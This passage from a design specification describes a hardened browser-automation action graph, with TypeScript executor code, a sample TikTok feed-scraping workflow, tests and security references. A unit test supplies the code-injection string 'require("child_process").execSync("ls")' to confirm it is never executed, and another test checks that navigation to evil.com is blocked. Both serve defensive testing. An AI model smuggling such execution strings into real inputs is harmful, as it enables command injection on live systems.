      // Evaluate condition
      if (action.condition) {
        const shouldExecute = this.conditionEval.evaluate(
          action.condition,
          { variables: context.variables, results }
        )

        if (!shouldExecute) {
          this.emit('action:skipped', { id: actionId, reason: 'condition-false' })
          continue
        }
      }

      // Execute action
      this.emit('action:start', { id: actionId, type: action.type })

      try {
        const result = await this.executeAction(action, context, results)
        results.set(actionId, { success: true, value: result })
        this.emit('action:complete', { id: actionId, result })
      } catch (error: any) {
        results.set(actionId, { success: false, error })
        this.emit('action:error', { id: actionId, error })

        if (action.required !== false) {
          throw error
        }
      }
    }

    // 5. Return results with resource stats
    return {
      results,
      resourceStats: monitor.getStats(),
      analysis
    }
  }

  private async executeAction(
    action: Action,
    context: ActionContext,
    results: Map<string, ActionResult>
  ): Promise<any> {
    const { page } = context

    // Resolve dynamic values using JMESPath
    const resolvedParams = this.resolveParams(action.params, context, results)
    const resolvedSelector = action.selector
      ? this.resolveValue(action.selector, context, results)
      : undefined

    // Execute based on type (NO custom or javascript!)
    switch (action.type) {
      case 'navigate':
        await page.goto(resolvedParams.url, {
          waitUntil: resolvedParams.waitUntil || 'domcontentloaded',
          timeout: action.timeout
        })
        return { url: page.url() }

      case 'click':
        await page.click(resolvedSelector!, { timeout: action.timeout })
        return { clicked: true }

      case 'extract':
        return await this.executeExtract(action, resolvedSelector!, resolvedParams, page)

      // ... other action types (same as before, minus custom/javascript)

      default:
        throw new Error(`Unknown action type: ${action.type}`)
    }
  }

  private async executeExtract(
    action: Action,
    selector: string,
    params: any,
    page: Page
  ): Promise<any> {
    let data: any

    // Extract based on type
    switch (params.type) {
      case 'text':
        data = await page.textContent(selector)
        break
      case 'html':
        data = await page.innerHTML(selector)
        break
      case 'property':
        data = await page.evaluate(
          ({ sel, prop }) => (document.querySelector(sel) as any)?.[prop],
          { sel: selector, prop: params.property }
        )
        break
      // ... other extract types
    }

    // Apply JMESPath transformation if specified
    if (params.transform?.type === 'jmespath') {
      data = this.jmespathEval.evaluate(params.transform.query, data)
    }

    return { data }
  }

  private resolveParams(
    params: any,
    context: ActionContext,
    results: Map<string, ActionResult>
  ): any {
    if (typeof params !== 'object' || params === null) {
      return params
    }

    const resolved: any = Array.isArray(params) ? [] : {}

    for (const [key, value] of Object.entries(params)) {
      if (this.isValueRef(value)) {
        resolved[key] = this.resolveValueRef(value, context, results)
      } else if (typeof value === 'object') {
        resolved[key] = this.resolveParams(value, context, results)
      } else {
        resolved[key] = value
      }
    }

    return resolved
  }

  private isValueRef(value: any): boolean {
    return value && typeof value === 'object' && 'type' in value
  }

  private resolveValueRef(
    ref: ValueRef,
    context: ActionContext,
    results: Map<string, ActionResult>
  ): any {
    switch (ref.type) {
      case 'literal':
        return ref.value

      case 'variable':
        return context.variables.get(ref.name!)

      case 'result':
        const [actionId, ...path] = ref.path!.split('.')
        let value = results.get(actionId)?.value
        for (const key of path) {
          value = value?.[key]
        }
        return value

      case 'expression':
        if (ref.expressionType === 'jmespath') {
          const data = { vars: Object.fromEntries(context.variables), results }
          return this.jmespathEval.evaluate(ref.expression!, data)
        } else if (ref.expressionType === 'math') {
          // Use expr-eval for math
          const Parser = require('expr-eval').Parser
          const parser = new Parser()
          const expr = parser.parse(ref.expression!)
          return expr.evaluate({
            ...Object.fromEntries(context.variables)
          })
        }
        throw new Error(`Unknown expression type: ${ref.expressionType}`)

      default:
        throw new Error(`Unknown value ref type: ${(ref as any).type}`)
    }
  }

  private topologicalSort(actions: Action[]): string[] {
    // Same as before
    const visited = new Set<string>()
    const visiting = new Set<string>()
    const order: string[] = []

    const visit = (id: string) => {
      if (visited.has(id)) return
      if (visiting.has(id)) {
        throw new Error(`Circular dependency detected at action: ${id}`)
      }

      visiting.add(id)

      const action = actions.find(a => a.id === id)!
      for (const depId of action.dependencies || []) {
        visit(depId)
      }

      visiting.delete(id)
      visited.add(id)
      order.push(id)
    }

    for (const action of actions) {
      visit(action.id)
    }

    return order
  }
}
```

---

## Implementation Reference

### Complete Working Example

```json
{
  "version": "1.0",

  "metadata": {
    "name": "TikTok For You Feed Sampler",
    "description": "Collect 50 For You feed videos with network interception",
    "author": "tokscope-system",
    "created": "2025-10-21T00:00:00Z",
    "tags": ["tiktok", "sampling", "for-you"]
  },

  "capabilities": {
    "allowedDomains": ["tiktok.com", "*.tiktok.com"],
    "maxNetworkRequests": 1000,
    "canSaveFiles": false,
    "canAccessSession": true
  },

  "limits": {
    "maxActions": 50,
    "maxDuration": 300000,
    "maxLoopIterations": 20,
    "maxInterceptedResponses": 500
  },

  "actions": [
    {
      "id": "nav-foryou",
      "type": "navigate",
      "params": {
        "url": "https://tiktok.com/foryou",
        "waitUntil": "networkidle"
      },
      "dependencies": [],
      "timeout": 30000
    },

    {
      "id": "wait-load",
      "type": "wait",
      "params": { "timeout": 2000 },
      "dependencies": ["nav-foryou"]
    },

    {
      "id": "start-intercept",
      "type": "intercept",
      "params": {
        "urlPattern": "/api/recommend/item_list/",
        "bodyParser": "json",
        "maxCaptures": 500
      },
      "dependencies": ["wait-load"]
    },

    {
      "id": "scroll-loop",
      "type": "loop",
      "params": {
        "count": 20,
        "variable": "scrollIndex",
        "action": {
          "type": "scroll",
          "params": { "y": 800 },
          "dependencies": []
        }
      },
      "dependencies": ["start-intercept"]
    },

    {
      "id": "extract-videos",
      "type": "extract-api",
      "params": {
        "transform": {
          "type": "jmespath",
          "query": "items[?video].{id: id, desc: desc, stats: stats, author: author}",
          "description": "Extract video metadata"
        }
      },
      "dependencies": ["scroll-loop"],
      "condition": {
        "operator": "greater_than",
        "left": {
          "type": "expression",
          "expressionType": "jmespath",
          "expression": "length(results.`start-intercept`.data)"
        },
        "right": { "type": "literal", "value": 0 }
      }
    },

    {
      "id": "check-count",
      "type": "conditional",
      "params": {
        "condition": {
          "operator": "greater_than_or_equal",
          "left": {
            "type": "expression",
            "expressionType": "jmespath",
            "expression": "length(results.`extract-videos`.data)"
          },
          "right": { "type": "literal", "value": 50 }
        },
        "thenActions": ["save-results"],
        "elseActions": ["more-scrolling"]
      },
      "dependencies": ["extract-videos"]
    },

    {
      "id": "save-results",
      "type": "extract-state",
      "params": {},
      "dependencies": ["check-count"]
    }
  ]
}
```

---

## Validation & Testing

### Unit Tests for Condition Evaluator

```typescript
// neko-portal-cdp/src/core/__tests__/ConditionEvaluator.test.ts
import { describe, it, expect } from 'vitest'
import { ConditionEvaluator } from '../ConditionEvaluator'

describe('ConditionEvaluator', () => {
  const evaluator = new ConditionEvaluator()

  it('should evaluate simple equality', () => {
    const condition = {
      operator: 'equals',
      left: { type: 'literal', value: 5 },
      right: { type: 'literal', value: 5 }
    }

    expect(evaluator.evaluate(condition, { variables: new Map(), results: new Map() }))
      .toBe(true)
  })

  it('should evaluate variable references', () => {
    const condition = {
      operator: 'greater_than',
      left: { type: 'variable', name: 'count' },
      right: { type: 'literal', value: 10 }
    }

    const variables = new Map([['count', 15]])

    expect(evaluator.evaluate(condition, { variables, results: new Map() }))
      .toBe(true)
  })

  it('should evaluate nested AND conditions', () => {
    const condition = {
      operator: 'and',
      conditions: [
        {
          operator: 'equals',
          left: { type: 'variable', name: 'mode' },
          right: { type: 'literal', value: 'production' }
        },
        {
          operator: 'greater_than',
          left: { type: 'variable', name: 'count' },
          right: { type: 'literal', value: 5 }
        }
      ]
    }

    const variables = new Map([
      ['mode', 'production'],
      ['count', 10]
    ])

    expect(evaluator.evaluate(condition, { variables, results: new Map() }))
      .toBe(true)
  })

  it('should prevent code injection attempts', () => {
    const maliciousCondition = {
      operator: 'equals',
      left: { type: 'literal', value: 'require("child_process").execSync("ls")' },
      right: { type: 'literal', value: 'test' }
    }

    // Should safely compare strings, not execute code
    expect(() =>
      evaluator.evaluate(maliciousCondition, { variables: new Map(), results: new Map() })
    ).not.toThrow()

    // Result should be false (string comparison)
    expect(evaluator.evaluate(maliciousCondition, { variables: new Map(), results: new Map() }))
      .toBe(false)
  })
})
```

### Integration Tests

```typescript
// neko-portal-cdp/src/core/__tests__/HardenedActionGraph.test.ts
import { describe, it, expect, beforeAll, afterAll } from 'vitest'
import { HardenedActionGraph } from '../HardenedActionGraph'
import { chromium, Browser, Page } from 'playwright'

describe('HardenedActionGraph Integration', () => {
  let browser: Browser
  let page: Page

  beforeAll(async () => {
    browser = await chromium.launch()
    const context = await browser.newContext()
    page = await context.newPage()
  })

  afterAll(async () => {
    await browser.close()
  })

  it('should execute valid workflow', async () => {
    const workflow = {
      version: '1.0',
      capabilities: {
        allowedDomains: ['example.com']
      },
      limits: {
        maxActions: 10,
        maxDuration: 30000
      },
      actions: [
        {
          id: 'nav-1',
          type: 'navigate',
          params: { url: 'https://example.com' },
          dependencies: []
        },
        {
          id: 'extract-1',
          type: 'extract',
          selector: 'h1',
          params: { type: 'text' },
          dependencies: ['nav-1']
        }
      ]
    }

    const graph = new HardenedActionGraph()
    const result = await graph.execute(workflow, {
      page,
      variables: new Map(),
      results: new Map()
    })

    expect(result.results.get('extract-1')?.success).toBe(true)
    expect(result.results.get('extract-1')?.value.data).toContain('Example Domain')
  })

  it('should reject workflow with disallowed domain', async () => {
    const workflow = {
      version: '1.0',
      capabilities: {
        allowedDomains: ['example.com']
      },
      actions: [
        {
          id: 'nav-evil',
          type: 'navigate',
          params: { url: 'https://evil.com' },
          dependencies: []
        }
      ]
    }

    const graph = new HardenedActionGraph()

    await expect(
      graph.execute(workflow, { page, variables: new Map(), results: new Map() })
    ).rejects.toThrow(/Domain .* not in allowedDomains/)
  })

  it('should enforce resource limits', async () => {
    const workflow = {
      version: '1.0',
      limits: {
        maxActions: 2
      },
      actions: [
        { id: 'action-1', type: 'wait', params: { timeout: 100 }, dependencies: [] },
        { id: 'action-2', type: 'wait', params: { timeout: 100 }, dependencies: ['action-1'] },
        { id: 'action-3', type: 'wait', params: { timeout: 100 }, dependencies: ['action-2'] }
      ]
    }

    const graph = new HardenedActionGraph()

    await expect(
      graph.execute(workflow, { page, variables: new Map(), results: new Map() })
    ).rejects.toThrow(/Action count exceeded/)
  })
})
```

---

## Appendix: Research & References

### Security Best Practices

1. **OWASP Secure Coding Practices**
   - Input validation
   - Output encoding
   - Least privilege
   - Defense in depth

2. **Capability-Based Security Model**
   - Object-capability model (Wikipedia)
   - E programming language principles
   - Capability-Based Security and Macaroons (Manning)

3. **Language-Based Sandboxing**
   - "Making Software Sandboxing Practical using Language-based Techniques" (SIGPLAN 2021)
   - "Language-based Sandboxing" (ACM SIGSAC 2024)

### Query Language Comparison

| Feature | JMESPath | JSONata | JSONPath |
|---------|----------|---------|----------|
| **Maturity** | ★★★★★ | ★★★★☆ | ★★★☆☆ |
| **Security** | No known CVEs | CVE-2024-27307 (fixed) | Limited scope |
| **Performance** | High | Medium | Medium |
| **Adoption** | AWS, Azure, GitHub | Node-RED, IoT | General purpose |
| **Specification** | Formal spec | Yes | Informal |
| **Transformation** | Limited | Advanced | None |
| **NPM Downloads/week** | 8,175,028 | 641,382 | Varies |

**Recommendation:** Use **JMESPath** for hardened DSL due to maturity, security track record, and industry adoption.

### Expression Evaluation Libraries

1. **expr-eval** (recommended for math)
   - NPM: `expr-eval`
   - No `eval()` or `Function()` - pure parser
   - CSP-compliant
   - Deterministic execution

2. **math.js**
   - More features but larger bundle
   - Advanced math functions
   - Unit conversions

3. **Filtrex**
   - Safe expression compiler
   - Excel-like syntax
   - Type coercion

### Validation Libraries

1. **Ajv (Another JSON Validator)**
   - JSON Schema Draft 7 support
   - Fast compilation
   - Custom keywords
   - Used by: Fastify, AWS, Microsoft

2. **joi**
   - Object schema validation
   - More ergonomic API
   - Runtime overhead

### Security Research

1. **CVE-2024-27307: JSONata Prototype Pollution**
   - Affected: JSONata >= 1.4.0, < 1.8.7 and >= 2.0.0, < 2.0.4
   - Impact: Remote code execution via transform operator
   - Fix: Update to >= 1.8.7 or >= 2.0.4
   - Mitigation: Avoid user-provided JSONata expressions

2. **JavaScript Eval Alternatives (2024)**
   - MDN: "eval() is a dangerous function"
   - CSP: `unsafe-eval` directive blocks Function() and eval()
   - Recommendation: Use parser libraries (expr-eval, math.js)

### Further Reading

- "Security Design Patterns" (OWASP)
- "Secure by Design" (Manning, 2019)
- "The Tangled Web: A Guide to Securing Modern Web Applications" (No Starch Press)
- AWS Lambda's use of JMESPath for safe querying
- Deno's permission model (capability-based)

---

## Document Metadata

- **Version:** 1.0
- **Status:** Design Specification
- **Last Updated:** 2025-10-21
- **Next Review:** 2025-11-21
- **Approvers:** Security Team, Architecture Team
- **Implementation Target:** neko-portal-cdp v2.0

---

## Glossary

- **AST (Abstract Syntax Tree):** Tree representation of code structure
- **Capability:** Unforgeable reference to a resource or permission
- **CSP (Content Security Policy):** Browser security mechanism
- **DSL (Domain-Specific Language):** Language specialized for a domain
- **Eval:** Dynamic code execution (unsafe)
- **JMESPath:** JSON query language (AWS-backed)
- **JSON Schema:** Vocabulary for validating JSON documents
- **Least Privilege:** Minimum permissions required
- **Prototype Pollution:** JavaScript vulnerability exploiting object prototypes
- **Sandboxing:** Isolated execution environment
- **TEE (Trusted Execution Environment):** Secure area of processor
- **Topological Sort:** Ordering nodes in directed acyclic graph

---

**End of Specification**
